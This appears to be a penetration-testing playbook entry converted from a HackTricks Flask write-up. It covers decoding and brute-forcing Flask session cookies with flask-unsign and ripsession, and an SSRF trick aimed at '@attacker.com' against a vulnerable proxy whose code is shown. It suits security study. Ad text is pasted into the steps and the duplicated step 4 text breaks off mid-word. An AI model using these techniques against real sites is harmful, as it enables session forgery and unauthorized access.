---
id: challenge-flask-d45411
name: Flask
description: Online Flask coockies decoder: https://www.kirsle.net/wizards/flask-session.cgi
category: web
triggers: [flask, sql_injection, unknown]
tools: [sqlmap, python]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-b2ec044a70e9
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Flask

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-b2ec044a70e9.json` (`TECH-5D59EFA74D0EE226`)
**Source validation:** `imported`

## When to use

- Flask
- sql_injection
- Unknown

## Steps

### 1. Manual

Get the first part of the cookie until the first point and Base64 decode it> The cookie is also signed using a password

```bash
echo "ImhlbGxvIg" | base64 -d
```

### 2. **Flask-Unsign**

Command line tool to fetch, decode, brute-force and craft session cookies of a Flask application by guessing secret keys. {% embed url="https://pypi.org/project/flask-unsign/" %}

```bash
pip3 install flask-unsign
```

### 3. **RIPsession**

Command line tool to brute-force websites using cookies crafted with flask-unsign. {% embed url="https://github.com/Tagvi/ripsession" %}

```bash
ripsession -u {target_ip} -c "{'logged_in': True, 'username': 'changeMe'}" -s password123 -f "user doesn't exist" -w wordlist.txt
```

### 4. Flask Proxy to SSRF

In this writeup it's explained how Flask allows a request starting with the charcter "@": Which in the following scenario: Could allow to introduce something like "@attacker.com" in order to cause a SSRF. Use Trickest to easily build and automate workflows powered by the world's most advanced community tools.\ Get Access Today: {% embed url="https://trickest.com/?utm_source=hacktricks&utm_medium=banner&utm_campaign=ppc&utm_content=flask" %} Learn AWS hacking from zero to hero with htARTE (HackTr Documented artifact: GET @/ HTTP/1.1 Host: target.com Connection: close

### 5. Flask Proxy to SSRF (command 2)

In this writeup it's explained how Flask allows a request starting with the charcter "@": Which in the following scenario: Could allow to introduce something like "@attacker.com" in order to cause a SSRF. Use Trickest to easily build and automate workflows powered by the world's most advanced community tools.\ Get Access Today: {% embed url="https://trickest.com/?utm_source=hacktricks&utm_medium=banner&utm_campaign=ppc&utm_content=flask" %} Learn AWS hacking from zero to hero with htARTE (HackTr

```python
from flask import Flask
from requests import get

app = Flask('__main__')
SITE_NAME = 'https://google.com/'

@app.route('/', defaults={'path': ''})
@app.route('/')
def proxy(path):
  return get(f'{SITE_NAME}{path}').content

app.run(host='0.0.0.0', port=8080)
```

## Placeholders to review

`SITE_NAME`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
